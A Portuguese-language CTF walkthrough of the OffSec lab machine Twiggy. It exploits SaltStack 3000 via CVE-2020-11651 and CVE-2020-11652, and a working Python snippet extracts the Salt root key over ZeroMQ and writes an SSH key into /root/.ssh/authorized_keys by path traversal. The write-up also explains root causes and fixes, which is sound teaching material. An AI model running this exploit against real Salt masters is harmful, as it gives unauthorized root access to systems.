---
tags: [pentest, ctf, writeup, "offsec", "saltstack"]
alvo: "192.168.119.62"
hostname: "twiggy"
plataforma: "OffSec"
servico: "saltstack"
cve: "CVE-2020-11651, CVE-2020-11652"
nivel: "Easy"
status: "rooted"
data: "2026-08-23"
atacante_ip: "192.168.45.216"
---

# Walkthrough — Twiggy (192.168.119.62)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `salt_rce_sync.py` (exploit customizado CVE-2020-11651/52), `salt_multi.py` (enumeração de métodos do Salt master), `twiggy_key.pub` (chave SSH injetada).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → portas 22, 53, 80, 4505, 4506, 8000
  → Enum: porta 8000 = SaltStack REST API, portas 4505/4506 = ZeroMQ (Salt Master)
    → CVE-2020-11651 (auth bypass) → root key extraída via _prep_auth_info
      → CVE-2020-11652 (directory traversal) → SSH key injetada em /root/.ssh/authorized_keys
        → SSH como root → proof.txt
```

**Resumo executivo:** O SaltStack Master versão 3000 é vulnerável a dois CVEs críticos (auth bypass + directory traversal). A combinação permite extrair a chave mestra de autenticação sem credenciais e usar path traversal para escrever arquivos arbitrários no servidor — neste caso, uma chave SSH pública em `/root/.ssh/authorized_keys`, obtendo acesso root direto sem precisar de escalação de privilégios.

---

## Como pensar neste alvo

- **Observação inicial:** portas 4505/4506 (ZeroMQ) são a assinatura do SaltStack. A porta 8000 confirmou com a REST API retornando JSON com clients `local`, `runner`, `wheel`.
- **Restrição:** a REST API exige autenticação (`401 Unauthorized`). Não há minions conectados ao master — comandos via `_send_pub` não executam em ninguém.
- **Pergunta ofensiva:** "O Salt Master 3000 é vulnerável ao CVE-2020-11651 que permite bypass de autenticação via ZeroMQ?"
- **Hipótese:** se o `_prep_auth_info` retornar a root key, posso usar funções `wheel` e `runner` diretamente no master.
- **Teste → resultado:** `_prep_auth_info` retornou a root key com sucesso. `_send_pub` falhou (sem minions). `wheel file_roots.write` com path traversal permitiu escrever arquivo arbitrário.

---

## Conceitos para iniciante total

### SaltStack (Salt)

- **O que é:** plataforma de automação de infraestrutura. Um "master" central controla múltiplos "minions" (servidores). A comunicação usa ZeroMQ (portas 4505/4506).
- **Por que o bug existe:** nas versões anteriores a 3000.2, o Salt Master não valida se requisições ao ZeroMQ são autenticadas. A função `_prep_auth_info` entrega a chave mestra (`root key`) para qualquer conexão — sem credencial alguma.
- **Efeito prático:** com a root key, o atacante pode executar qualquer função administrativa do Salt: rodar comandos nos minions, ler/escrever arquivos no master, listar configurações.
- **Analogia:** é como o cofre de um banco entregar a chave-mestra para qualquer pessoa que pergunte "qual é a chave?".

### Path Traversal (Directory Traversal)

- **O que é:** técnica que usa sequências `../` para sair de um diretório permitido e acessar outros locais do sistema de arquivos.
- **Por que o bug existe:** a função `file_roots.write` do Salt recebe um caminho (`path`) e concatena com o diretório base (`/srv/salt`), mas não normaliza nem valida se o resultado fica dentro do diretório permitido.
- **Efeito prático:** escrever `/srv/salt/../../../../root/.ssh/authorized_keys` resolve para `/root/.ssh/authorized_keys` — acesso SSH como root.
- **Analogia:** se um hotel só permite acesso ao andar 3, mas você digita "andar 3, depois desce 3 andares, depois sobe até o cofre do subsolo" — e o elevador obedece.

### SSH Authorized Keys

- **O que é:** o arquivo `~/.ssh/authorized_keys` contém chaves públicas que o servidor SSH aceita para login sem senha.
- **Por que funciona como vetor:** se você escreve sua chave pública nesse arquivo, o servidor SSH te aceita como o dono daquele diretório home — neste caso, root.
- **Efeito prático:** acesso SSH como root sem precisar da senha.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.119.62` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.216` |
| Hostname | `twiggy` (sem domínio virtual) |
| Ferramentas usadas | `nmap, curl, whatweb, searchsploit, python3 (salt module), ssh-keygen, ssh` |
| Dependência Python | `pip install salt` (módulo salt para interagir com ZeroMQ) |

> ⚠️ Variáveis só aparecem AQUI. No corpo, todos os IPs e portas são valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.119.62
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Nmap scan report for 192.168.119.62
Host is up (0.20s latency).
Not shown: 65529 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
53/tcp   open  domain
80/tcp   open  http
4505/tcp open  unknown
4506/tcp open  unknown
8000/tcp open  http-alt
```

**O que observar:** 6 portas abertas. As portas 4505 e 4506 são a assinatura do SaltStack (ZeroMQ publish + request). Porta 8000 pode ser a REST API do Salt.

**Decisão tomada:** scan detalhado nas 6 portas para confirmar versões.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,53,80,4505,4506,8000 -sC -sV -oN /tmp/nmap_192.168.119.62.txt 192.168.119.62
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,53,80,4505,4506,8000` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
53/tcp   open  domain  NLnet Labs NSD
80/tcp   open  http    nginx 1.16.1
|_http-title: Home | Mezzanine
4505/tcp open  zmtp    ZeroMQ ZMTP 2.0
4506/tcp open  zmtp    ZeroMQ ZMTP 2.0
8000/tcp open  http    nginx 1.16.1
|_http-title: Site doesn't have a title (application/json).
```

**O que observar:**
- `http-title: Home | Mezzanine` → CMS Mezzanine (Django) na porta 80
- Portas 4505/4506 → **ZeroMQ ZMTP 2.0** — confirma SaltStack
- Porta 8000 → `application/json` — API REST do Salt
- nginx 1.16.1 serve como proxy reverso

**Decisão tomada:** o vetor mais crítico são as portas 4505/4506 (SaltStack). Verificar se é vulnerável ao CVE-2020-11651 antes de qualquer enumeração web.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** confirmar o SaltStack e verificar se a REST API aceita comandos sem autenticação.

### Enumeração HTTP (porta 80)

```bash
curl -sI http://192.168.119.62 | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:**

```
Server: nginx/1.16.1
```

```bash
whatweb http://192.168.119.62
```

**Saída obtida:**

```
http://192.168.119.62 [200 OK] Bootstrap, HTML5, HTTPServer[nginx/1.16.1],
  JQuery[1.8.3], Title[Home | Mezzanine], X-Frame-Options[SAMEORIGIN], nginx[1.16.1]
```

Mezzanine CMS genérico, sem versão exposta. Sem pistas adicionais na porta 80.

### Enumeração da REST API (porta 8000)

```bash
curl -s http://192.168.119.62:8000
```

**Saída obtida:**

```json
{
  "clients": ["local", "local_async", "local_batch", "local_subset",
               "runner", "runner_async", "ssh", "wheel", "wheel_async"],
  "return": "Welcome"
}
```

A REST API do SaltStack responde listando todos os clients disponíveis — confirma Salt Master com API habilitada.

**Teste de execução via API (sem autenticação):**

```bash
curl -s -X POST "http://192.168.119.62:8000/run" \
  -H "Accept: application/json" \
  -d 'client=local&tgt=*&fun=cmd.run&arg=id'
```

**Saída obtida:**

```
401 Unauthorized — No permission
Powered by CherryPy 5.6.0
```

A REST API exige autenticação. Mas o canal ZeroMQ (porta 4506) é o vetor real do CVE-2020-11651.

### Identificação da vulnerabilidade

```bash
searchsploit saltstack
```

**Saída obtida:**

```
Saltstack 3000.1 - Remote Code Execution | multiple/remote/48421.txt
```

O exploit cobre CVE-2020-11651 (auth bypass) e CVE-2020-11652 (directory traversal). Salt 3000 está dentro da faixa vulnerável (< 3000.2).

**Decisão tomada:** usar o exploit 48421 para extrair a root key via ZeroMQ na porta 4506. Não é necessário feroxbuster — o vetor é o SaltStack, não o Mezzanine.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** o SaltStack 3000 permite extração da root key via `_prep_auth_info` sem autenticação (CVE-2020-11651)?

```bash
searchsploit -m 48421
```

O exploit requer o módulo Python `salt`. Instalação em venv:

```bash
python3 -m venv /tmp/salt_env
source /tmp/salt_env/bin/activate
pip install salt
```

### Confirmar que o vetor existe no alvo

**Etapa 1 — Verificar se o master responde e se é vulnerável:**

```bash
source /tmp/salt_env/bin/activate
python3 48421.txt --master 192.168.119.62 --port 4506 --exec "id"
```

**Saída obtida:**

```
[+] Checking salt-master (192.168.119.62:4506) status... ONLINE
[+] Checking if vulnerable to CVE-2020-11651... YES
[*] root key obtained: YW+X7MyAJUrsskh2mt7TkF3FvyJaWLbGfylEiu5AdjFu9Rr8ggmt+HuXNPmPn9rfU1T7rmGnPCY=
[+] Attemping to execute id on 192.168.119.62
[+] Successfully scheduled job: 20260823201754262861
```

**O que acontece internamente:**

1. O script conecta ao ZeroMQ na porta 4506
2. Envia `{'cmd': '_prep_auth_info'}` — função que deveria ser restrita
3. O master responde com a **root key** (chave mestra de autenticação)
4. Com essa chave, `--exec` envia um comando via `_send_pub` para todos os minions

**Problema descoberto:** o comando é enviado via `_send_pub` (pub/sub para minions), mas este master não tem minions conectados:

```python
# Verificação via wheel key.list_all
{'minions': [], 'minions_pre': [], 'minions_rejected': [], 'minions_denied': []}
```

Sem minions, `_send_pub` não executa em ninguém. Preciso usar funções `wheel` que rodam **no master**.

### Execução do exploit — CVE-2020-11652 (directory traversal)

**Estratégia:** usar `wheel file_roots.write` com path traversal para injetar uma chave SSH pública em `/root/.ssh/authorized_keys`.

**Etapa 1 — Gerar chave SSH:**

```bash
ssh-keygen -t ed25519 -f /tmp/twiggy_key -N "" -q
```

**Etapa 2 — Injetar chave via path traversal:**

```python
source /tmp/salt_env/bin/activate
python3 -c "
import salt.transport.client, warnings
warnings.filterwarnings('ignore')

opts = {
    'transport': 'zeromq', 'pki_dir': '/tmp', 'id': 'root',
    'log_level': 'error', 'master_ip': '192.168.119.62',
    'master_port': '4506', 'auth_timeout': 5,
    'auth_tries': 1, 'master_uri': 'tcp://192.168.119.62:4506'
}
channel = salt.transport.client.ReqChannel.factory(opts, crypt='clear')

# CVE-2020-11651: extrair root key
rets = channel.send({'cmd': '_prep_auth_info'}, timeout=5)
root_key = rets[2]['root']

# Ler chave pública SSH gerada
with open('/tmp/twiggy_key.pub') as f:
    pubkey = f.read().strip()

# CVE-2020-11652: path traversal via file_roots.write
# Base = /srv/salt → path = ../../../../root/.ssh/authorized_keys
# Resolve para: /srv/salt/../../../../root/.ssh/authorized_keys = /root/.ssh/authorized_keys
msg = {
    'key': root_key,
    'cmd': 'wheel',
    'fun': 'file_roots.write',
    'path': '../../../../root/.ssh/authorized_keys',
    'data': pubkey,
    'saltenv': 'base',
}
rets = channel.send(msg, timeout=10)
print(rets)
"
```

**Saída obtida:**

```
{'tag': 'salt/wheel/20260823202823769908', 'data': {
  'return': 'Wrote data to file /srv/salt/../../../../root/.ssh/authorized_keys',
  'success': True,
  'fun': 'wheel.file_roots.write'}}
```

**Explicação do que acontece:**

| Componente | Função |
|---|---|
| `_prep_auth_info` | CVE-2020-11651 — extrai root key sem autenticação |
| `wheel file_roots.write` | Função administrativa que escreve arquivos no file_roots |
| `path: ../../../../root/.ssh/authorized_keys` | CVE-2020-11652 — path traversal sai de `/srv/salt` e escreve em `/root/.ssh/` |
| `data: <pubkey>` | Conteúdo da chave SSH pública |

**Etapa 3 — Conectar via SSH:**

```bash
ssh -i /tmp/twiggy_key -o StrictHostKeyChecking=no root@192.168.119.62 "id && whoami && hostname"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) grupos=0(root)
root
twiggy
```

**Root obtido diretamente** — sem necessidade de escalação de privilégios.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
ssh -i /tmp/twiggy_key root@192.168.119.62 \
  "id; cat /etc/passwd | grep -v nologin | grep -v false; uname -a; cat /etc/os-release | head -3"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) grupos=0(root)
root:x:0:0:root:/root:/bin/bash
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
Linux twiggy 3.10.0-1127.8.2.el7.x86_64 #1 SMP Tue May 12 16:57:42 UTC 2020 x86_64
NAME="CentOS Linux"
VERSION="7 (Core)"
ID="centos"
```

**Serviços rodando:**

| Serviço | Porta | Observação |
|---|---|---|
| sshd | 22 | OpenSSH 7.4 |
| named (NSD) | 53 | DNS server |
| nginx | 80, 8000 | Proxy para Mezzanine e Salt API |
| salt-api | 8080 (local) | CherryPy, acessível via nginx na 8000 |
| salt-master | 4505, 4506 | ZeroMQ — vulnerável |

**Salt version:**

```
salt-master 3000
```

Confirma versão vulnerável (< 3000.2).

**Flag de usuário:** não existe `local.txt` nesta máquina — o exploit dá root direto.

---

## Fase 5 — Escalação de Privilégios

**Não necessária** — o foothold já é root.

O exploit CVE-2020-11651 + CVE-2020-11652 escreve arquivos como root (o salt-master roda como `user: root` conforme a configuração). A injeção da SSH key dá acesso root direto.

**Flag de root:**

```bash
cat /root/proof.txt
```

```
adb1751c087e10f2f40a7164a228b985
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina** — a exploração é via protocolo ZeroMQ (binário), não HTTP interceptável.

O Burp poderia interceptar requisições à REST API (porta 8000), mas ela exige autenticação e não é o vetor real. O ataque usa o módulo Python `salt` para falar diretamente com o ZeroMQ na porta 4506.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `--exec "id"` agenda job mas ninguém executa | `_send_pub` envia para minions, mas `minions: []` — nenhum minion conectado | Usar funções `wheel` (executam no master) em vez de `_send_pub` (envia para minions) |
| `file_roots.read` com path traversal retorna lista vazia | O path traversal funciona para write mas read valida de forma diferente, ou o file_roots base não contém o arquivo | Usar `file_roots.write` para injetar SSH key em vez de tentar ler arquivos |
| `config.update_config` adiciona `.conf` ao nome | Comportamento documentado do Salt — `update_config` é para arquivos de configuração | Usar `file_roots.write` que não modifica o nome do arquivo |
| Metasploit falha com `undefined method 'to_msgpack' for Regexp` | Bug na versão do Metasploit com serialização msgpack | Usar exploit Python diretamente (48421.txt do SearchSploit) |
| `pip install salt` falha com PEP 668 | Python 3.13 no Kali rejeita instalação global | Criar venv: `python3 -m venv /tmp/salt_env` |
| Reverse shell via `bash /dev/tcp` não conecta | Comandos enviados via `_send_pub` para minions inexistentes, não executam no master | Trocar de `_send_pub` para `runner salt.cmd` ou `wheel` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2020-11651 (auth bypass) | A função `_prep_auth_info` no ZeroMQ request server não valida se o chamador é autenticado — qualquer conexão TCP recebe a root key | Atualizar Salt para ≥ 3000.2 ou ≥ 2019.2.4. Restringir acesso às portas 4505/4506 via firewall (só minions autorizados). |
| CVE-2020-11652 (directory traversal) | `file_roots.write` e `file_roots.read` concatenam o path do usuário com o diretório base sem normalizar — `../` escapa do diretório permitido | Mesma atualização. Adicionalmente, validar que o path resolvido permanece dentro do file_roots. |
| Salt Master rodando como root | Configuração padrão (`user: root`) — qualquer RCE no salt-master é automaticamente root | Rodar salt-master como usuário não-privilegiado com capabilities mínimas. |

---

## Glossário

- **SaltStack (Salt)** — plataforma de automação e gerenciamento de configuração; usa arquitetura master/minion.
- **ZeroMQ (ØMQ)** — biblioteca de mensageria assíncrona; Salt a usa para comunicação master↔minion nas portas 4505 (publish) e 4506 (request/reply).
- **Root key** — chave mestra do Salt Master que autentica todas as operações administrativas (runner, wheel).
- **Wheel** — módulo do Salt que executa funções administrativas diretamente no master (gerenciamento de keys, file_roots, config).
- **Runner** — módulo do Salt para tarefas no master (orquestração, jobs, execução de comandos).
- **Minion** — agente Salt instalado nos servidores gerenciados; recebe comandos do master.
- **`_prep_auth_info`** — função interna do Salt que retorna informações de autenticação (incluindo a root key) — deveria ser restrita.
- **`_send_pub`** — função que publica comandos no canal ZeroMQ para execução nos minions.
- **Path traversal** — técnica que usa `../` para escapar de um diretório base e acessar outros locais do filesystem.
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **SSH authorized_keys** — arquivo que lista chaves públicas aceitas para login SSH sem senha.
- **CherryPy** — framework web Python usado pelo Salt para servir a REST API.
- **Mezzanine** — CMS baseado em Django (nesta máquina, era distração — não é o vetor).
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell interativo.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Identificação do serviço crítico (SaltStack) pelas portas 4505/4506
- [x] Versão do Salt confirmada (3000 < 3000.2 = vulnerável)
- [x] Vetor confirmado no alvo: `_prep_auth_info` retornou root key
- [x] Minions verificados (nenhum) — ajuste de estratégia para wheel/runner
- [x] `file_roots.write` com path traversal confirmado funcional
- [x] SSH key injetada e acesso root confirmado
- [x] Flag localizada em `/root/proof.txt`
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → portas 22, 53, 80, 4505, 4506, 8000
  → curl porta 8000 → SaltStack REST API confirmada
    → searchsploit "saltstack" → CVE-2020-11651/CVE-2020-11652
      → _prep_auth_info (ZeroMQ 4506) → root key extraída
        → _send_pub falha (sem minions) → pivot para wheel functions
          → wheel file_roots.write + path traversal → SSH key em /root/.ssh/authorized_keys
            → ssh -i key root@192.168.119.62 → root
              → cat /root/proof.txt → adb1751c087e10f2f40a7164a228b985
```
